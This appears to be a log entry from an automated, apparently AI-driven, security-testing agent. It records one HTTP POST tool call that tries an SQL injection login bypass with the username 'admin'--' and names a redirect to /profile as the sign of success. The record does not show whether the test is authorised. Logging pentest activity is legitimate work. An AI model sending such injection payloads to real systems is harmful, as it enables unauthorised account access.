# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if 302 to /profile means SQLi bypass worked","directly_call_identifier":"sqli_login_admin_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin'--\u0026password=anything","redirect-times":0,"show-request":"yes","timeout":10}}
```

